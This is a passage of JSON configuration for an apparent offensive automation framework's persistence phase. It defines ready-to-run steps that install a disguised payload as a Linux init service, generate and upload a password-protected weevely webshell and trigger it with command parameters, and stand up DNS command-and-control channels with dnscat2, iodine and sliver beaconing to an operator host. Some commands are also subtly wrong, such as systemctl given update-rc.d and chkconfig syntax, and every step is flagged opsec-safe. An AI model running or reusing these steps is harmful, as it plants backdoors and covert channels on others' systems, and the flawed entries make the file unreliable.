          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Payload Format Verify",
          "label": "Payload Format Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_startup_folder_payload_format_verify_file.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.service-persistence-linux",
      "phase": "persistence",
      "label": "SERVICE PERSISTENCE LINUX",
      "summary": "Backdoor existing services and install replacement daemons",
      "risk": "R2",
      "noise": "low",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "payload",
          "type": "file",
          "required": true
        },
        {
          "key": "name",
          "type": "text",
          "required": false,
          "default": "tsupdd"
        }
      ],
      "operations": [
        {
          "name": "Init Script Install",
          "label": "Init Script Install",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_service_persistence_linux_init_script_install_cp.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "cp",
          "args": [
            "{payload}",
            "/etc/init.d/{name}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Init Defaults Enable",
          "label": "Init Defaults Enable",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_service_persistence_linux_init_defaults_enable_systemctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "{name}",
            "defaults"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Chkconfig Enable",
          "label": "Chkconfig Enable",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_service_persistence_linux_chkconfig_enable_systemctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "--add",
            "{name}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Service Enable Now",
          "label": "Service Enable Now",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_service_persistence_linux_service_enable_now_systemctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "enable",
            "--now",
            "{name}.service"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Service Status Verify",
          "label": "Service Status Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_service_persistence_linux_service_status_verify_systemctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "status",
            "{name}.service",
            "--no-pager"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "RC Dir Inventory",
          "label": "RC Dir Inventory",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_service_persistence_linux_rc_dir_inventory_ls.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "ls",
          "args": [
            "-la",
            "/etc/rc.local",
            "/etc/init.d/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Rc Local Dump",
          "label": "Rc Local Dump",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_service_persistence_linux_rc_local_dump_cat.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "/etc/rc.local"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Xinetd Config Check",
          "label": "Xinetd Config Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_service_persistence_linux_xinetd_config_check_grep.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-r",
            "{name}",
            "/etc/xinetd.d/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Daemon Process Verify",
          "label": "Daemon Process Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_service_persistence_linux_daemon_process_verify_ps.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "ps",
          "args": [
            "aux"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Listener Verify",
          "label": "Listener Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_service_persistence_linux_listener_verify_ss.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "ss",
          "args": [
            "-tlnp"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Service Log Verify",
          "label": "Service Log Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_service_persistence_linux_service_log_verify_journalctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "journalctl",
          "args": [
            "-u",
            "{name}.service",
            "-n",
            "30",
            "--no-pager"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Init Perms Verify",
          "label": "Init Perms Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_service_persistence_linux_init_perms_verify_stat.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "stat",
          "args": [
            "-c",
            "%a %U %G %n",
            "/etc/init.d/{name}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.webshell-persistence",
      "phase": "persistence",
      "label": "WEBSHELL PERSISTENCE",
      "summary": "Deploy persistent webshells and verify access over time",
      "risk": "R2",
      "noise": "low",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "url",
          "type": "url",
          "required": true
        },
        {
          "key": "path",
          "type": "file",
          "required": false,
          "default": "{artifacts}/shell.php"
        },
        {
          "key": "pass",
          "type": "password",
          "required": false,
          "default": "tsecpass"
        }
      ],
      "operations": [
        {
          "name": "Shell Generate",
          "label": "Shell Generate",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_webshell_persistence_shell_generate_weevely.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            },
            {
              "key": "pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pass"
            }
          ],
          "runner": "script",
          "binary": "weevely",
          "args": [
            "generate",
            "{pass}",
            "{path}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Shell Session",
          "label": "Shell Session",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_webshell_persistence_shell_session_weevely.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            },
            {
              "key": "pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pass"
            }
          ],
          "runner": "script",
          "binary": "weevely",
          "args": [
            "{url}/uploads/{path}",
            "{pass}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Shell Upload",
          "label": "Shell Upload",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_webshell_persistence_shell_upload_curl.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            },
            {
              "key": "pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pass"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-F",
            "file=@{path}",
            "{url}/upload.php"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Shell Trigger Verify",
          "label": "Shell Trigger Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_webshell_persistence_shell_trigger_verify_curl.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            },
            {
              "key": "pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pass"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "{url}/uploads/{path}?cmd=whoami"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Shell Header Verify",
          "label": "Shell Header Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_webshell_persistence_shell_header_verify_curl.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            },
            {
              "key": "pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pass"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-skI",
            "{url}/uploads/{path}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Shell Path Check",
          "label": "Shell Path Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_webshell_persistence_shell_path_check_httpx_pd.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            },
            {
              "key": "pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pass"
            }
          ],
          "runner": "script",
          "binary": "httpx-pd",
          "args": [
            "-u",
            "{url}/uploads/{path}",
            "-sc",
            "-silent",
            "-nc"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "ASPX Shell Trigger",
          "label": "ASPX Shell Trigger",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_webshell_persistence_aspx_shell_trigger_curl.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            },
            {
              "key": "pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pass"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "{url}/uploads/shell.aspx?cmd=whoami"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "JSP Shell Trigger",
          "label": "JSP Shell Trigger",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_webshell_persistence_jsp_shell_trigger_curl.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            },
            {
              "key": "pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pass"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "{url}/uploads/shell.jsp?cmd=id"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Webshell Detection Sweep",
          "label": "Webshell Detection Sweep",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_webshell_persistence_webshell_detection_sweep_nuclei.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            },
            {
              "key": "pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pass"
            }
          ],
          "runner": "script",
          "binary": "nuclei",
          "args": [
            "-u",
            "{url}",
            "-tags",
            "webshell,backdoor",
            "-silent",
            "-nc"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Shell Artifact Verify",
          "label": "Shell Artifact Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_webshell_persistence_shell_artifact_verify_file.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            },
            {
              "key": "pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pass"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{path}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Shell Fingerprint",
          "label": "Shell Fingerprint",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_webshell_persistence_shell_fingerprint_sha256sum.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            },
            {
              "key": "pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pass"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{path}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Shell Source Pattern Scan",
          "label": "Shell Source Pattern Scan",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_webshell_persistence_shell_source_pattern_scan_grep.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            },
            {
              "key": "pass",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pass"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-rE",
            "eval|system|passthru|exec",
            "{path}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.dns-persistence",
      "phase": "persistence",
      "label": "DNS PERSISTENCE",
      "summary": "Maintain DNS-based callback channel for persistent access",
      "risk": "R2",
      "noise": "low",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "domain",
          "type": "domain",
          "required": true
        },
        {
          "key": "lhost",
          "type": "target",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "Server Start",
          "label": "Server Start",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_dns_persistence_server_start_dnscat2.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "dnscat2",
          "args": [
            "{domain}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Tunnel Server Start",
          "label": "Tunnel Server Start",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_dns_persistence_tunnel_server_start_iodined.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "iodined",
          "args": [
            "-f",
            "-P",
            "tsec",
            "10.0.0.1",
            "t.{domain}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "NS Delegation Verify",
          "label": "NS Delegation Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_dns_persistence_ns_delegation_verify_dig.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "dig",
          "args": [
            "+short",
            "t.{domain}",
            "NS"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "TXT Beacon Verify",
          "label": "TXT Beacon Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_dns_persistence_txt_beacon_verify_dig.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "dig",
          "args": [
            "@{lhost}",
            "beacon.t.{domain}",
            "TXT"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "CNAME Beacon Verify",
          "label": "CNAME Beacon Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_dns_persistence_cname_beacon_verify_dig.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "dig",
          "args": [
            "@{lhost}",
            "beacon.t.{domain}",
            "CNAME"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "DNS Listener Restart",
          "label": "DNS Listener Restart",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_dns_persistence_dns_listener_restart_sliver.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "dns",
            "--lport",
            "53",
            "--domains",
            "t.{domain}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Session Liveness Check",
          "label": "Session Liveness Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_dns_persistence_session_liveness_check_sliver.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "sessions"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Port 53 Bind Verify",
          "label": "Port 53 Bind Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_dns_persistence_port_53_bind_verify_ss.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "ss",
          "args": [
            "-ulnp"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "DNS Beacon Capture",
          "label": "DNS Beacon Capture",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_dns_persistence_dns_beacon_capture_tcpdump.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "tcpdump",
          "args": [
            "-i",
            "eth0",
            "-c",
            "20",
            "-nn",
            "port",
            "53"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Beacon Traffic Filter",
          "label": "Beacon Traffic Filter",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_dns_persistence_beacon_traffic_filter_tshark.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-i",
            "eth0",
            "-Y",
            "dns.qry.name contains \"t.{domain}\"",
            "-a",
            "duration:30"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Resolver Round Trip",
          "label": "Resolver Round Trip",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_dns_persistence_resolver_round_trip_nslookup.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "nslookup",
          "args": [
            "beacon.t.{domain}",
            "{lhost}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Domain Expiry Check",
          "label": "Domain Expiry Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_dns_persistence_domain_expiry_check_whois.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "whois",
          "args": [
            "{domain}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.cloud-persistence",
      "phase": "persistence",
      "label": "CLOUD PERSISTENCE",
      "summary": "Probe cloud control-plane persistence vectors keylessly",
      "risk": "R2",
      "noise": "low",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "bucket",
          "type": "text",
          "required": true
        },
        {
          "key": "region",
